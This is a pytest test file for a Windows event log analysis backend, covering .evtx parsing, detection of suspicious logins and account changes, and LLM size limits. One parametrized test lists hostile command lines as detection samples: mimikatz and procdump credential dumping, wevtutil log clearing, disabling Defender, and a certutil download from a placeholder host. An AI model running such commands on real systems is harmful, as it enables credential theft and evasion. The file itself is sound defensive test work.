"""Windows event log tests, using real .evtx files and hand-written events."""

from __future__ import annotations

import asyncio
import gzip
import json
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from backend import agent, windows_events
from backend.main import app
from backend.windows_events import evtx_to_json_lines

ROOT = Path(__file__).resolve().parent.parent
FIXTURES = ROOT / "tests" / "fixtures"
SECURITY = "Microsoft-Windows-Security-Auditing"


@pytest.fixture(autouse=True)
def heuristic(monkeypatch):
    monkeypatch.setenv("AI_PROVIDER", "heuristic")


@pytest.fixture
def client(monkeypatch):
    monkeypatch.setattr("backend.security.RateLimitMiddleware._allowed", lambda *_: True)
    return TestClient(app, base_url="http://localhost")


def fixture(name: str) -> bytes:
    return gzip.decompress((FIXTURES / f"{name}.evtx.gz").read_bytes())


def event(time: str, event_id: int, provider: str = SECURITY, **data) -> str:
    return json.dumps({
        "TimeCreated": f"2026-11-15T{time}Z", "EventID": event_id, "Computer": "PC1",
        "Provider": provider, "EventData": data,
    })


def analyze(*lines: str) -> dict:
    return asyncio.run(agent.analyze_logs("\n".join(lines)))


def found(result: dict) -> list[tuple[str, str]]:
    return [(e["event_title"], e["severity"]) for e in result["timeline"]]


def upload(client, data: bytes, name: str):
    return client.post("/api/analyze/file", files={"file": (name, data, "application/octet-stream")})


@pytest.mark.parametrize("suffix", [".evtx", ".evtx.gz"])
def test_real_failed_login_is_read_from_evtx(client, suffix):
    data = fixture("Security_short_selected")
    res = upload(client, gzip.compress(data) if suffix.endswith("gz") else data, "Security" + suffix)
    assert res.status_code == 200
    body = res.json()
    assert body["lines_analyzed"] == 7
    [login] = body["timeline"]
    assert (login["event_title"], login["source_ip"]) == ("Failed login", "23.94.153.202")
    assert login["timestamp"] == "2016-06-29T15:24:36"
    assert "against: Administrator" in login["description"]


def test_real_account_creation(client):
    body = upload(client, fixture("new-user-security"), "Security.evtx").json()
    # The ordinary "Users" group is not reported, only the new account.
    assert found(body)[0] == ("User account created", "Warning")
    assert "IEUser" in body["timeline"][0]["description"]


def test_windows_sample_tells_the_whole_story():
    result = analyze((ROOT / "samples" / "sample_windows.jsonl").read_text())
    assert [t for t, _ in found(result)] == [
        "Brute-force login attempts",
        "Successful login after repeated failures",
        "Encoded PowerShell command",
        "User account created",
        "User added to privileged group",
        "Suspicious service installed",
        "Backup deletion",
        "Event log cleared",
    ]
    # Actions by the taken-over account are raised to Critical.
    assert {severity for _, severity in found(result)} == {"Critical"}
    assert "203.0.113.71 logged in as helpdesk after 6 failed attempts" in result["summary"]


def test_routine_events_are_quiet():
    result = analyze(
        event("09:00:00", 4624, TargetUserName="SYSTEM", LogonType=5),
        event("09:00:01", 4624, TargetUserName="dana", LogonType=2, IpAddress="127.0.0.1"),
        event("09:00:02", 4672, SubjectUserName="SYSTEM"),
        event("09:00:03", 4688, SubjectUserName="dana", CommandLine="powershell.exe -File backup.ps1"),
        event("09:00:04", 4688, SubjectUserName="dana", CommandLine="powershell -ExecutionPolicy RemoteSigned"),
        event("09:00:05", 4732, TargetUserName="Users", TargetSid="S-1-5-32-545"),
    )
    assert result["timeline"] == []


def test_same_id_from_another_provider_is_ignored():
    assert analyze(event("09:00:00", 1102, provider="SomeApp"))["timeline"] == []


def test_remote_desktop_from_public_address():
    result = analyze(
        event("09:00:00", 4624, TargetUserName="dana", LogonType=10, IpAddress="::ffff:8.8.8.8"),
        event("09:00:01", 4624, TargetUserName="dana", LogonType=10, IpAddress="10.0.0.4"),
    )
    assert found(result) == [("Remote Desktop login from the internet", "Warning")]
    assert result["timeline"][0]["source_ip"] == "8.8.8.8"


@pytest.mark.parametrize(
    ("command", "title"),
    [
        ("mimikatz.exe sekurlsa::logonpasswords", "Credential dumping"),
        ("procdump -ma lsass.exe out.dmp", "Credential dumping"),
        ("wevtutil.exe cl Security", "Event log cleared by command"),
        ("powershell Set-MpPreference -DisableRealtimeMonitoring $true", "Security software disabled"),
        ("certutil -urlcache -f http://x.example/a a.exe", "Suspicious download command"),
    ],
)
def test_attack_commands(command, title):
    result = analyze(event("09:00:00", 1, provider="Microsoft-Windows-Sysmon", CommandLine=command))
    assert found(result) == [(title, "Critical")]


def test_evtx_dump_and_winlogbeat_layouts():
    dump = {"Event": {
        "System": {
            "Provider": {"#attributes": {"Name": "Microsoft-Windows-Eventlog"}},
            "EventID": {"#attributes": {"Qualifiers": 1}, "#text": 1102}, "Computer": "PC1",
            "TimeCreated": {"#attributes": {"SystemTime": "2026-11-15T09:00:00Z"}},
        },
        "UserData": {"LogFileCleared": {"SubjectUserName": "eve"}},
    }}
    beat = {"@timestamp": "2026-11-15T10:00:00Z", "winlog": {
        "event_id": "4720", "provider_name": SECURITY, "computer_name": "PC1",
        "event_data": {"TargetUserName": "new", "SubjectUserName": "eve"},
    }}
    result = analyze(json.dumps(dump), json.dumps(beat))
    assert [t for t, _ in found(result)] == ["Event log cleared", "User account created"]
    assert "by eve" in result["timeline"][0]["description"]


def test_damaged_file_is_still_read_and_reported(client):
    data = bytearray(fixture("Security_short_selected"))
    data[4096 + 512 + 24] ^= 0xFF  # inside the first record
    res = upload(client, bytes(data), "Security.evtx")
    assert res.status_code == 200
    assert "1 section(s) of the event log could not be read" in res.json()["summary"]


@pytest.mark.parametrize("data", [b"not an event log", b"ElfFile\x00" + b"\x00" * 50])
def test_invalid_evtx_is_rejected(client, data):
    res = upload(client, data, "x.evtx")
    assert res.status_code == 400
    assert "valid .evtx" in res.json()["detail"]


def test_event_limit(monkeypatch):
    monkeypatch.setattr(windows_events, "MAX_EVENTS", 3)
    with pytest.raises(ValueError, match="too large"):
        evtx_to_json_lines(fixture("Security_short_selected"))


def test_very_large_logs_are_not_sent_to_the_llm(monkeypatch):
    async def fail(*_):
        raise AssertionError("LLM should not be called")

    monkeypatch.setenv("AI_PROVIDER", "gemini")
    monkeypatch.setenv("GEMINI_API_KEY", "test-key")
    monkeypatch.setattr(agent, "MAX_LLM_CHUNKS", 1)
    monkeypatch.setattr(agent, "_call_gemini", fail)
    result = analyze(*["x" * 1000] * 100)
    assert result["provider_used"] == "heuristic"
    assert "too large for AI analysis" in result["summary"]
